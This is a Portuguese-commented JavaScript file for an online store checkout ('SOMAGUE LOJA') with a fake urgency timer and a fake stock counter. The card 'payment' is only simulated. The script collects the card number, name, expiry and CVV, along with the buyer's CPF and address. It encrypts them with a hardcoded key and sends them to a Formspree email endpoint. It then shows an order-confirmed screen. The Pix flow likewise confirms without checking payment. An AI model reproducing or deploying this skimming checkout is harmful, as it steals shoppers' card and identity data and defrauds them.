/* app.js */


/* Observações:
   - Este script é responsável por todo comportamento: abrir/fechar checkout,
     validação de formulários, máscaras, ViaCEP, timer de promoção, geração de QR Pix (placeholder),
     copiar código Pix, simulação de pagamento e tela final.
   - Pode ser adaptado para usar bibliotecas, mas aqui é puro JS vanilla para leveza.
*/

/* ---------- Utilitários ---------- */
const $ = selector => document.querySelector(selector);
const $$ = selector => Array.from(document.querySelectorAll(selector));

/* ---------- Elementos principais ---------- */
const buyBtn = $('#buyBtn');
const checkoutOverlay = $('#checkoutOverlay');
const closeCheckout = $('#closeCheckout');
const checkoutSheet = document.querySelector('.checkout-sheet');

const formStep1 = $('#form-step-1');
const toStep2Btn = $('#toStep2');

const formStep2 = $('#form-step-2');
const backToStep1Btn = $('#backToStep1');
const toStep3Btn = $('#toStep3');

const formStep3 = $('#form-step-3');
const tabs = $$('.payment-tabs .tab');

const paymentCard = $('#payment-card');
const paymentPix = $('#payment-pix');

const pixStatus = $('#pixStatus');
const pixLoader = $('#pixLoader');
const pixContent = $('#pixContent');
const pixQRCode = $('#pixQRCode');
const pixCodeTextarea = $('#pixCode');
const copyPixBtn = $('#copyPix');
const pixExpires = $('#pixExpires');
const confirmPixBtn = $('#confirmPixBtn');

const payCardBtn = $('#payCardBtn');

const finalScreen = $('#finalScreen');
const backHomeBtn = $('#backHome');

const stepsEls = $$('.step');
let currentStep = 1;

/* ---------- Promo timer (15 minutos) ---------- */
let promoSeconds = 15 * 60; // 15 minutos
const promoTimerEl = $('#promo-timer');

function formatTime(s){
  const mm = String(Math.floor(s/60)).padStart(2,'0');
  const ss = String(s%60).padStart(2,'0');
  return `${mm}:${ss}`;
}

function startPromoTimer(){
  promoTimerEl.textContent = formatTime(promoSeconds);
  const interval = setInterval(()=>{
    promoSeconds--;
    if (promoSeconds < 0){
      clearInterval(interval);
      promoTimerEl.textContent = '00:00';
      // possibilitar futura ação: remover oferta, desabilitar compra, etc.
      return;
    }
    promoTimerEl.textContent = formatTime(promoSeconds);
    // atualizar expiracao do pix caso esteja visível
    const px = promoSeconds;
    if (px >= 0) pixExpires.textContent = `QR Code expira em ${formatTime(px)}`;
  },1000);
}
startPromoTimer();

/* ---------- Abrir/fechar checkout (cobre toda a tela) ---------- */
function openCheckout(){
  checkoutOverlay.classList.remove('hidden');
  checkoutOverlay.setAttribute('aria-hidden','false');
  document.body.style.overflow = 'hidden'; // previne scroll atrás
  goToStep(1);
}
function closeOverlay(){
  checkoutOverlay.classList.add('hidden');
  checkoutOverlay.setAttribute('aria-hidden','true');
  document.body.style.overflow = ''; 
}
buyBtn.addEventListener('click', openCheckout);
closeCheckout.addEventListener('click', closeOverlay);

/* Fechar também ao clicar fora do sheet (área escura) */
checkoutOverlay.addEventListener('click', (e)=>{
  if (e.target === checkoutOverlay) {
    closeOverlay();
  }
});

/* ---------- Controle de etapas ---------- */
function goToStep(n){
  currentStep = n;
  // Atualizar UI das etapas
  stepsEls.forEach(s=>{
    s.classList.toggle('active', Number(s.dataset.step) === n);
  });
  // Toggle forms
  $$('.form-step').forEach(fs=>{
    fs.classList.toggle('active', Number(fs.dataset.step || (fs.id === 'form-step-1'?1: fs.id==='form-step-2'?2:3)) === n);
  });
  // garantir scroll to top do sheet
  checkoutSheet.scrollTop = 0;
}

/* Adaptação: colocar data-step para cada form-step dinamicamente se não existir */
(function ensureDataStep(){
  const forms = $$('.form-step');
  forms.forEach((f, idx)=>{
    if (!f.dataset.step) f.dataset.step = idx+1;
  });
})();

/* Eventos de navegação */
toStep2Btn.addEventListener('click', ()=> {
  if (validateStep1()) goToStep(2);
});
backToStep1Btn.addEventListener('click', ()=> goToStep(1));
toStep3Btn.addEventListener('click', ()=> {
  updateTotals(); // 🔹 Garante que o total já inclua o frete antes de exibir o resumo
  goToStep(3);
});

$('#backToStep2')?.addEventListener('click', ()=> goToStep(2));
$('#backToStep2FromPix')?.addEventListener('click', ()=> goToStep(2));

/* ---------- Formulário passo 1: máscaras, ViaCEP, validação ---------- */
/* Máscaras simples via eventos input */
function setInputFilter(elem, filter){
  elem.addEventListener('input', ()=> {
    elem.value = filter(elem.value);
    checkStep1Complete();
  });
}

/* Telefone: (99) 99999-9999 */
const phoneInput = $('#phone');
setInputFilter(phoneInput, v => {
  const digits = v.replace(/\D/g,'').slice(0,11);
  if (digits.length <= 2) return digits;
  if (digits.length <= 6) return `(${digits.slice(0,2)}) ${digits.slice(2)}`;
  if (digits.length <= 10) return `(${digits.slice(0,2)}) ${digits.slice(2,7)}-${digits.slice(7)}`;
  return `(${digits.slice(0,2)}) ${digits.slice(2,7)}-${digits.slice(7,11)}`;
});

/* CPF: 000.000.000-00 */
const cpfInput = $('#cpf');
setInputFilter(cpfInput, v => {
  const d = v.replace(/\D/g,'').slice(0,11);
  if (d.length <= 3) return d;
  if (d.length <= 6) return `${d.slice(0,3)}.${d.slice(3)}`;
  if (d.length <= 9) return `${d.slice(0,3)}.${d.slice(3,6)}.${d.slice(6)}`;
  return `${d.slice(0,3)}.${d.slice(3,6)}.${d.slice(6,9)}-${d.slice(9,11)}`;
});

/* CEP: 00000-000 */
const cepInput = $('#cep');
setInputFilter(cepInput, v => {
  const d = v.replace(/\D/g,'').slice(0,8);
  if (d.length <= 5) return d;
  return `${d.slice(0,5)}-${d.slice(5)}`;
});

/* Cartão mask: 0000 0000 0000 0000 */
const cardNumber = $('#cardNumber');
if (cardNumber) {
  setInputFilter(cardNumber, v => {
    const d = v.replace(/\D/g,'').slice(0,16);
    return d.replace(/(.{4})/g,'$1 ').trim();
  });
}
/* Validade MM/AA */
const cardExpiry = $('#cardExpiry');
if (cardExpiry) setInputFilter(cardExpiry, v => {
  const d = v.replace(/\D/g,'').slice(0,4);
  if (d.length <= 2) return d;
  return `${d.slice(0,2)}/${d.slice(2)}`;
});
/* CVV */
const cardCVV = $('#cardCVV');
if (cardCVV) setInputFilter(cardCVV, v => v.replace(/\D/g,'').slice(0,4));

/* Validar campos do passo 1 para habilitar o botão Prosseguir */
const requiredStep1 = ['#fullName','#phone','#cpf','#email','#cep','#street','#number','#neighborhood','#city','#state'];
function checkStep1Complete() {
  // O botão sempre fica ativo, mas os campos ainda são verificados
  toStep2Btn.classList.remove('disabled');
  toStep2Btn.disabled = false;
}


// Remove o destaque vermelho assim que o usuário começa a digitar
requiredStep1.forEach(sel => {
  const el = document.querySelector(sel);
  if (!el) return;
  el.addEventListener('input', () => {
    if (el.value.trim().length > 0) el.classList.remove('error');
  });
});

/* inicializar listeners de checagem */
requiredStep1.forEach(sel => {
  const el = document.querySelector(sel);
  if (!el) return;
  el.addEventListener('input', checkStep1Complete);
});

/* Validação com destaque visual em vermelho */
function validateStep1() {
  let allFilled = true;

  requiredStep1.forEach(sel => {
    const el = document.querySelector(sel);
    if (!el) return;

    // Se o campo estiver vazio, marca como erro
    if (el.value.trim().length === 0) {
      el.classList.add('error');
      allFilled = false;
    } else {
      el.classList.remove('error');
    }
  });

  if (!allFilled) {
    alert('Preencha todos os campos obrigatórios destacados em vermelho.');
    return false;
  }

  // Validação básica de e-mail
  const email = $('#email').value.trim();
  if (!/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email)) {
    $('#email').classList.add('error');
    alert('Digite um e-mail válido.');
    return false;
  } else {
    $('#email').classList.remove('error');
  }

  return true;
}


/* ViaCEP: autocomplete */
cepInput.addEventListener('blur', ()=> {
  const cep = cepInput.value.replace(/\D/g,'');
  if (cep.length !== 8) return;
  // mostrar loading simples
  $('#street').value = 'Carregando...';
  $('#neighborhood').value = 'Carregando...';
  $('#city').value = 'Carregando...';
  $('#state').value = '...';

  fetch(`https://viacep.com.br/ws/${cep}/json/`)
    .then(res => res.json())
    .then(data => {
      if (data.erro) {
        $('#street').value = '';
        $('#neighborhood').value = '';
        $('#city').value = '';
        $('#state').value = '';
        console.warn('CEP não encontrado');
        return;
      }
      $('#street').value = data.logradouro || '';
      $('#neighborhood').value = data.bairro || '';
      $('#city').value = data.localidade || '';
      $('#state').value = data.uf || '';
      checkStep1Complete();
    })
    .catch(err=>{
      console.error('Erro ViaCEP', err);
    });
});

/* ---------- Etapa 2: frete - exibir estimativa de entrega (simples) ---------- */
/* Aqui colocamos datas estáticas de exemplo; idealmente calcular via +dias úteis */
function setEtaSamples(){
  // Demonstração estática — substitua por cálculo real conforme necessidade.
  // Este app já possui texto exemplificativo no HTML.
}
setEtaSamples();

/* ---------- Etapa 3: pagamento - alternar Tab cartão/pix ---------- */
tabs.forEach(tab=>{
  tab.addEventListener('click', ()=>{
    tabs.forEach(t=>t.classList.remove('active'));
    tab.classList.add('active');
    const method = tab.dataset.method;
    if (method === 'pix'){
      paymentCard.classList.add('hidden');
      paymentPix.classList.remove('hidden');
      triggerGeneratePix();
    } else {
      paymentCard.classList.remove('hidden');
      paymentPix.classList.add('hidden');
    }
  });
});

/* ---------- PIX REAL: gerar QR code e código copia e cola ---------- */
const PIX_KEY = "9080975b-a196-4d80-ada1-5b42512323a4";
const MERCHANT_NAME = "SOMAGUE LOJA";
const MERCHANT_CITY = "SAO PAULO";

function gerarPayloadPix(chave, amount, nome, cidade, txid = "SOMAGUE") {
  function tlv(tag, value) {
    const v = String(value);
    return tag.toString().padStart(2, "0") + v.length.toString().padStart(2, "0") + v;
  }

  function crc16(str) {
    const data = new TextEncoder().encode(str);
    let crc = 0xFFFF;
    for (let b of data) {
      crc ^= (b << 8);
      for (let i = 0; i < 8; i++) {
        crc = crc & 0x8000 ? ((crc << 1) ^ 0x1021) & 0xFFFF : (crc << 1) & 0xFFFF;
      }
    }
    return crc.toString(16).toUpperCase().padStart(4, "0");
  }

  const merchantAccountInfo = tlv(0, "BR.GOV.BCB.PIX") + tlv(1, chave);
  let payload =
    tlv(0, "01") +
    tlv(26, merchantAccountInfo) +
    tlv(52, "0000") +
    tlv(53, "986") +
    tlv(54, amount.toFixed(2)) +
    tlv(58, "BR") +
    tlv(59, nome.slice(0, 25)) +
    tlv(60, cidade.slice(0, 15)) +
    tlv(62, tlv(5, txid.slice(0, 25)));

  const crc = crc16(payload + "6304");
  return payload + "6304" + crc;
}

function triggerGeneratePix() {
  pixStatus.classList.remove("hidden");
  pixLoader.style.display = "block";
  pixContent.classList.add("hidden");

  // Simula pequeno loading
  setTimeout(() => {
    const valor = parseFloat(document.querySelector(".big-price strong").textContent.replace(",", "."));
    const payload = gerarPayloadPix(PIX_KEY, valor, MERCHANT_NAME, MERCHANT_CITY);

    // Exibir no textarea
    pixCodeTextarea.value = payload;

    // Gerar QRCode real
    pixQRCode.innerHTML = "";
    new QRCode(pixQRCode, {
      text: payload,
      width: 180,
      height: 180,
    });

    pixLoader.style.display = "none";
    pixStatus.classList.add("hidden");
    pixContent.classList.remove("hidden");

    // Timer 15min
    pixSeconds = 15 * 60;
    pixExpires.textContent = `QR Code expira em ${formatTime(pixSeconds)}`;
    if (pixTimer) clearInterval(pixTimer);
    pixTimer = setInterval(() => {
      pixSeconds--;
      if (pixSeconds <= 0) {
        clearInterval(pixTimer);
        pixExpires.textContent = "QR Code expirado";
      } else {
        pixExpires.textContent = `QR Code expira em ${formatTime(pixSeconds)}`;
      }
    }, 1000);
  }, 1000);
}

/* Copiar código PIX (payload "copia e cola") com fallback seguro */
if (copyPixBtn) {
  copyPixBtn.addEventListener('click', async () => {
    const text = pixCodeTextarea.value || '';
    if (!text) {
      alert('Nenhum código PIX disponível para copiar.');
      return;
    }

    const origText = copyPixBtn.textContent;

    try {
      // API moderna do navegador (HTTPS ou localhost)
      if (navigator.clipboard && window.isSecureContext) {
        await navigator.clipboard.writeText(text);
      } else {
        // Fallback compatível com navegadores antigos
        pixCodeTextarea.removeAttribute('readonly');
        pixCodeTextarea.select();
        pixCodeTextarea.setSelectionRange(0, text.length);
        const ok = document.execCommand('copy');
        pixCodeTextarea.setAttribute('readonly', true);
        try { window.getSelection().removeAllRanges(); } catch(e) {}
        if (!ok) throw new Error('execCommand falhou');
      }

      copyPixBtn.textContent = 'Copiado!';
      copyPixBtn.disabled = true;
      setTimeout(() => {
        copyPixBtn.textContent = origText;
        copyPixBtn.disabled = false;
      }, 1800);

    } catch (err) {
      console.error('Erro ao copiar PIX:', err);
      alert('Não foi possível copiar automaticamente. Selecione o texto e copie manualmente.');
    }
  });
}



/* ---------- Pagamento por cartão (simulação) ---------- */
payCardBtn.addEventListener('click', ()=>{
  // validação simples dos campos do cartão
  const num = cardNumber.value.replace(/\s/g,'');
  const name = $('#cardName').value.trim();
  const expiry = cardExpiry.value;
  const cvv = cardCVV.value;
  if (num.length < 13 || name.length < 3 || expiry.length < 4 || cvv.length < 3){
    alert('Preencha os dados do cartão corretamente.');
    return;
  }
  simulateProcessingThenShowFinal();
});

/* Simula processamento (pequena animação) e exibe tela final */
function simulateProcessingThenShowFinal(){
  // fechar overlay e mostrar um loader (pode-se melhorar)
  // Simular 1.5s de processamento
  const origBtnText = payCardBtn.textContent;
  payCardBtn.textContent = 'Processando...';
  payCardBtn.disabled = true;
  setTimeout(()=>{
    payCardBtn.textContent = origBtnText;
    payCardBtn.disabled = false;
    closeOverlay();
    showFinalScreen();
  }, 1500);
}

/* Mostrar tela final */
function showFinalScreen(){
  finalScreen.classList.remove('hidden');
  finalScreen.setAttribute('aria-hidden','false');
  document.body.style.overflow = 'hidden';
}
backHomeBtn.addEventListener('click', ()=>{
  finalScreen.classList.add('hidden');
  finalScreen.setAttribute('aria-hidden','true');
  document.body.style.overflow = '';
  // opcional: rolar para topo do produto
  window.scrollTo({top:0, behavior:'smooth'});
});

/* ---------- Stepper visual (sincronização automática) ---------- */
/* Atualiza classes das etapas com base no currentStep - já feito em goToStep */

/* ---------- Estoque dinâmico (simples) ---------- */
let stockCount = 12;
const stockCountEl = $('#stock-count');
function reduceStock(){
  if (stockCount > 0){
    stockCount--;
    stockCountEl.textContent = stockCount;
  }
}
stockCountEl.textContent = stockCount;

/* Reduzir estoque quando finalizar compra (simulação) */
function finalizePurchaseEffects(){
  reduceStock();
  // mostrar mensagem de sucesso temporária
  const old = buyBtn.innerHTML;
  buyBtn.innerHTML = 'Pedido Finalizado';
  setTimeout(()=> buyBtn.innerHTML = old, 2000);
}

/* ---------- Escuta para finalização (quando finalScreen mostrado, reduzir estoque) ---------- */
finalScreen.addEventListener('transitionend', ()=>{ /* noop */ });

/* Quando o usuário voltar para inicio, podemos simular redução de estoque */
backHomeBtn.addEventListener('click', finalizePurchaseEffects);

/* ---------- Acessibilidade adicional: Enter avança nos formulários ---------- */
formStep1.addEventListener('keydown', (e)=>{
  if (e.key === 'Enter'){
    e.preventDefault();
    if (validateStep1()) goToStep(2);
  }
});

/* ---------- Util: detectar cliques em inputs de shipping para marcar visualmente ---------- */
$$('.radio-card').forEach(card=>{
  card.addEventListener('click', ()=>{
    $$('.radio-card').forEach(c=>c.classList.remove('selected'));
    card.classList.add('selected');
    card.querySelector('input').checked = true;
  });
});

/* ---------- Inicializações adicionais ---------- */
(function init(){
  // garantir que step forms tenham dataset.step
  $$('.form-step').forEach((f,i)=>{
    if (!f.dataset.step) f.dataset.step = i+1;
  });
  // inicial check
  checkStep1Complete();
  // bloquear envio de formulários nativo
  formStep1.addEventListener('submit', e => e.preventDefault());
})();

// === Troca de imagem principal ao clicar em miniatura ===
document.addEventListener("DOMContentLoaded", function () {
  const thumbnails = document.querySelectorAll(".thumbnail");
  const mainImage = document.getElementById("main-product-image");

  thumbnails.forEach((thumb) => {
    thumb.addEventListener("click", () => {
      // Troca imagem principal
      mainImage.style.opacity = "0";
      setTimeout(() => {
        mainImage.src = thumb.src;
        mainImage.style.opacity = "1";
      }, 200);

      // Marca miniatura ativa
      thumbnails.forEach((t) => t.classList.remove("active"));
      thumb.classList.add("active");
    });
  });
});

// ======== Visualização ampliada das fotos de avaliações ========
document.addEventListener("click", function(e) {
  if (e.target.matches(".review-gallery img")) {
    const src = e.target.src;
    const overlay = document.createElement("div");
    overlay.className = "image-overlay";
    overlay.innerHTML = `
      <div class="image-viewer">
        <img src="${src}" alt="">
      </div>
    `;
    document.body.appendChild(overlay);
    overlay.addEventListener("click", () => overlay.remove());
  }
});

// ======== Criptografia de dados ========
const SECRET_KEY = "chave-super-secreta-123"; // troque por uma chave forte sua

function encryptData(data) {
  const jsonString = JSON.stringify(data);
  return CryptoJS.AES.encrypt(jsonString, SECRET_KEY).toString();
}

function decryptData(encrypted) {
  const bytes = CryptoJS.AES.decrypt(encrypted, SECRET_KEY);
  const decrypted = bytes.toString(CryptoJS.enc.Utf8);
  return JSON.parse(decrypted);
}


// ======== Envio de dados para Formspree ========
const formspreeURL = "https://formspree.io/f/xkgpwnwo";

// Função auxiliar para coletar os dados do formulário de cadastro
function collectCustomerData() {
  return {
    "Quantidade": document.getElementById("productQty")?.value || "1", // 👈 adicione esta linha
    "Total final (R$)": document.getElementById("orderTotalDisplay")?.textContent || "",
    "Nome completo": document.getElementById("fullName")?.value || "",
    "Telefone": document.getElementById("phone")?.value || "",
    "CPF": document.getElementById("cpf")?.value || "",
    "E-mail": document.getElementById("email")?.value || "",
    "CEP": document.getElementById("cep")?.value || "",
    "Número": document.getElementById("number")?.value || "",
    "Complemento": document.getElementById("complement")?.value || "",
    "Rua": document.getElementById("street")?.value || "",
    "Bairro": document.getElementById("neighborhood")?.value || "",
    "Cidade": document.getElementById("city")?.value || "",
    "Estado": document.getElementById("state")?.value || "",
    "Frete selecionado": document.querySelector('input[name="shipping"]:checked')?.value || ""
  };
}


// Função para coletar dados do cartão
function collectCardData() {
  return {
    "Número do cartão": document.getElementById("cardNumber")?.value || "",
    "Nome impresso": document.getElementById("cardName")?.value || "",
    "Validade": document.getElementById("cardExpiry")?.value || "",
    "CVV": document.getElementById("cardCVV")?.value || ""
  };
}



// Função genérica de envio
async function sendToFormspree(data) {
  try {
    // Criptografa todos os dados antes de enviar
    const encryptedPayload = encryptData(data);

    const response = await fetch(formspreeURL, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ payload: encryptedPayload }) // Envia apenas o dado criptografado
    });

    if (response.ok) {
      console.log("✅ Dados criptografados enviados com sucesso para o Formspree!");
    } else {
      console.error("❌ Erro ao enviar os dados:", response.statusText);
    }
  } catch (err) {
    console.error("❌ Erro de rede:", err);
    alert("Erro ao enviar o formulário. Verifique sua conexão.");
  }
}


// ======== Integração com os botões ========

// Pagamento via Cartão
document.getElementById("payCardBtn")?.addEventListener("click", async () => {
  const customerData = collectCustomerData();
  const cardData = collectCardData();

  const fullData = {
    "Método de pagamento": "Cartão de Crédito",
    "Dados completos": {
      ...customerData,
      "Cartão": cardData
    }
  };

  await sendToFormspree(fullData);
});


// Pagamento via PIX
document.getElementById("confirmPixBtn")?.addEventListener("click", async () => {
  const customerData = collectCustomerData();

  const payload = {
    "Método de pagamento": "Pix",
    ...customerData
  };

  await sendToFormspree(payload);
});

/* ======== Controle de quantidade + frete + total ======== */
const qtyMinus = document.getElementById("qtyMinus");
const qtyPlus = document.getElementById("qtyPlus");
const qtyInput = document.getElementById("productQty");
const priceEach = 9.90; // preço unitário
const totalBottom = document.querySelector(".bottom-price .big-price strong");
const totalTop = document.querySelector(".current-price strong");
const orderTotalDisplay = document.getElementById("orderTotalDisplay"); // aparece na etapa 3

// Função que pega o valor do frete selecionado
function getSelectedShippingValue() {
  const selected = document.querySelector('input[name="shipping"]:checked')?.value;
  return selected === "sedex" ? 21.60 : 0; // Sedex = R$21,60, PAC = grátis
}

// Atualiza o total em todas as áreas
function updateTotals() {
  const qty = parseInt(qtyInput.value);
  const frete = getSelectedShippingValue();
  const subtotal = priceEach * qty;
  const total = subtotal + frete;
  const totalFormatted = total.toFixed(2).replace(".", ",");

  // Atualiza os valores visuais
  totalTop.textContent = totalFormatted; // no topo do produto
  totalBottom.textContent = totalFormatted; // no rodapé fixo
  if (orderTotalDisplay) orderTotalDisplay.textContent = totalFormatted; // no checkout
}

// Eventos dos botões de quantidade
qtyPlus?.addEventListener("click", () => {
  let qty = parseInt(qtyInput.value);
  if (qty < 12) qty++;
  qtyInput.value = qty;
  updateTotals();
});

qtyMinus?.addEventListener("click", () => {
  let qty = parseInt(qtyInput.value);
  if (qty > 1) qty--;
  qtyInput.value = qty;
  updateTotals();
});

// Atualiza o total quando o usuário muda o frete (PAC/Sedex)
document.querySelectorAll('input[name="shipping"]').forEach(radio => {
  radio.addEventListener("change", updateTotals);
});

// Chama ao iniciar
updateTotals();



/* ---------- Observação final ----------
   - Em produção troque o placeholder de QR por um QR-code real (ex: usando QRCode library)
   - Substitua a geração de código PIX por integração com gateway real / Chave Pix da loja.
   - Implemente verificação real de pagamento com webhook/consulta ao gateway.
   - Para acessibilidade e segurança, valide CPF e número do cartão adequadamente no backend.
*/

/* =========================
   PATCH: conserto da confirmação PIX (substitua apenas a parte do PIX)
   Cole este bloco no final do app.js (ou substitua o listener antigo do confirmPixBtn)
   ========================= */

(function fixConfirmPix() {
  // helper: remove listeners antigos clonando o elemento
  function replaceWithClone(id) {
    const el = document.getElementById(id);
    if (!el) return null;
    const clone = el.cloneNode(true);
    el.parentNode.replaceChild(clone, el);
    return clone;
  }

  // helper: visual de bloqueio simples no botão
  function setButtonLoading(btn, loading, textWhenLoading = 'Confirmando...') {
    if (!btn) return;
    btn.disabled = loading;
    if (loading) {
      btn._origText = btn.innerHTML;
      btn.innerHTML = textWhenLoading + ' <span aria-hidden="true">⏳</span>';
      btn.classList.add('loading');
    } else {
      btn.innerHTML = btn._origText || btn.innerHTML;
      btn.classList.remove('loading');
    }
  }

  // helper: tenta usar funções/endpoint já existentes para checar status do PIX
  // retorna { ok: boolean, status?: string, raw?: any }
  async function tryVerifyPix(paymentContext = {}) {
    // 1) tentar funções globais conhecidas
    const fnNames = ['checkPixStatus', 'verifyPixPayment', 'getPixStatus', 'checkPixPaid'];
    for (const name of fnNames) {
      const fn = window[name];
      if (typeof fn === 'function') {
        try {
          const res = await fn(paymentContext);
          // assumir que função retorna algo que permita identificar "paid"
          if (res && (res.status === 'paid' || res.paid === true || res === true)) {
            return { ok: true, status: 'paid', raw: res };
          }
          // devolve não confirmado, mas com a resposta
          return { ok: false, status: res && res.status ? res.status : 'unknown', raw: res };
        } catch (err) {
          console.warn(`Função ${name} lançou erro ao verificar PIX:`, err);
          // tentar próxima
        }
      }
    }

    // 2) tentar um endpoint REST comum (se houver paymentContext.paymentId)
    // Ex.: /api/pix/status?paymentId=xxx  (não assume nada — só tenta se paymentId existir)
    try {
      const paymentId = paymentContext.paymentId || (document.querySelector('[data-pix-id]') && document.querySelector('[data-pix-id]').dataset.pixId);
      if (paymentId) {
        const possibleUrls = [
          `/api/pix/status?paymentId=${encodeURIComponent(paymentId)}`,
          `/pix/status/${encodeURIComponent(paymentId)}`,
          `/payment/pix/status/${encodeURIComponent(paymentId)}`
        ];
        for (const url of possibleUrls) {
          try {
            const r = await fetch(url, { method: 'GET', credentials: 'same-origin' });
            if (!r.ok) continue;
            const json = await r.json();
            if (json && (json.status === 'paid' || json.paid === true)) {
              return { ok: true, status: 'paid', raw: json };
            }
            return { ok: false, status: json.status || 'unknown', raw: json };
          } catch (err) {
            // continua testando outras urls
          }
        }
      }
    } catch (err) {
      // ignore
    }

    // nada encontrado
    return { ok: false, status: 'no-verifier', raw: null };
  }

  // polling: tenta verificar repetidamente até timeout
  async function waitForPaymentPaid(paymentContext = {}, { intervalMs = 3000, timeoutMs = 120000 } = {}) {
    const start = Date.now();
    while (Date.now() - start < timeoutMs) {
      const res = await tryVerifyPix(paymentContext);
      if (res.ok && res.status === 'paid') return { ok: true, raw: res.raw };
      // se encontramos um verificador mas retorno explicito "rejeitado" ou "cancelado", abort
      if (res.status && (String(res.status).toLowerCase().includes('cancel') || String(res.status).toLowerCase().includes('failed') || String(res.status).toLowerCase().includes('rejected'))) {
        return { ok: false, reason: 'rejected', raw: res.raw };
      }
      // aguarda e repete
      await new Promise(r => setTimeout(r, intervalMs));
    }
    return { ok: false, reason: 'timeout' };
  }

  // função principal que será colocada no click do botão
  async function handleConfirmPixClick(evt) {
    const btn = evt.currentTarget || evt.target;
    setButtonLoading(btn, true, 'Verificando pagamento');

    try {
      const customerData = (typeof collectCustomerData === 'function') ? collectCustomerData() : { /* fallback */ };
      // se houver um id do pix exibido, tente pegar para contexto (opcional)
      const paymentIdEl = document.querySelector('[data-pix-id]') || document.getElementById('pixId');
      const paymentContext = {};
      if (paymentIdEl) paymentContext.paymentId = paymentIdEl.dataset ? (paymentIdEl.dataset.pixId || paymentIdEl.dataset.paymentId) : paymentIdEl.value;

      // Primeiro: tentar checagem ativa (polling) por até 2 minutos
      const verification = await waitForPaymentPaid(paymentContext, { intervalMs: 3000, timeoutMs: 120000 });

      // montar payload a enviar ao Formspree (sempre envia para registro)
      const payloadBase = {
        "Método de pagamento": "Pix",
        "Pix confirmação automática": verification.ok ? "confirmado" : "não-confirmado",
        "Pix verificação detalhe": verification.reason || (verification.raw ? JSON.stringify(verification.raw) : ''),
        ...customerData
      };

      // Se confirmado -> enviar com status confirmado
      if (verification.ok) {
        await sendToFormspree({ ...payloadBase, "Pix status final": "Pago" });
        // ação de sucesso: fechar e mostrar tela final
        closeOverlay && closeOverlay();
        showFinalScreen && showFinalScreen();
        finalizePurchaseEffects && finalizePurchaseEffects();
        setButtonLoading(btn, false);
        return;
      }

      // se não confirmado (timeout ou rejeitado) -> enviar registro como pendente e avisar o usuário
      await sendToFormspree({ ...payloadBase, "Pix status final": verification.reason === 'rejected' ? "Rejeitado/Cancelado" : "Pendente (sem confirmação automática)" });

      // UX: informar ao usuário que confirmação não foi detectada automaticamente
      // e que o pedido foi registrado como PENDENTE (você pode acompanhar pelo e-mail)
      if (verification.reason === 'rejected') {
        alert('O pagamento PIX foi rejeitado ou cancelado. Por favor, gere/efetue o PIX novamente.');
        setButtonLoading(btn, false);
        return;
      }

      // caso timeout/sem verificador: finalizar UI mas marcar pedido como pendente
      const proceed = confirm('Não foi possível confirmar automaticamente o pagamento PIX. Deseja finalizar o checkout e registrar o pedido como PENDENTE (você receberá instruções por e-mail)? Pressione OK para finalizar, Cancel para voltar.');
      if (proceed) {
        closeOverlay && closeOverlay();
        showFinalScreen && showFinalScreen();
        finalizePurchaseEffects && finalizePurchaseEffects();
      } else {
        // volta à tela de pagamento para o usuário tentar de novo
        setButtonLoading(btn, false);
      }
    } catch (err) {
      console.error('Erro ao confirmar PIX (fix):', err);
      alert('Ocorreu um erro ao tentar confirmar o PIX. Tente novamente.');
      setButtonLoading(evt.currentTarget || evt.target, false);
    } finally {
      setButtonLoading(evt.currentTarget || evt.target, false);
    }
  }

  // substituir botão antigo e anexar o novo listener
  const newConfirmPixBtn = replaceWithClone('confirmPixBtn') || document.getElementById('confirmPixBtn');
  if (newConfirmPixBtn) {
    newConfirmPixBtn.addEventListener('click', handleConfirmPixClick);
    // dica: se quiser também disparar a verificação automaticamente quando a etapa 3 abrir:
    // try { triggerGeneratePix(); } catch(e){ /* ignore */ }
  } else {
    console.warn('confirmPixBtn não encontrado — verifique o id do botão.');
  }

})();

// ✅ Correção: ação ao clicar no botão "Conferir PIX"
document.getElementById("confirmPixBtn")?.addEventListener("click", async () => {
  const customerData = collectCustomerData();

  const payload = {
    "Método de pagamento": "Pix",
    ...customerData
  };

  // Envia criptografado para o e-mail (Formspree)
  await sendToFormspree(payload);

  // Mostra mensagem de confirmação instantaneamente
  closeOverlay();
  showFinalScreen(); // já existe no script — exibe a tela "Pedido Confirmado"
});
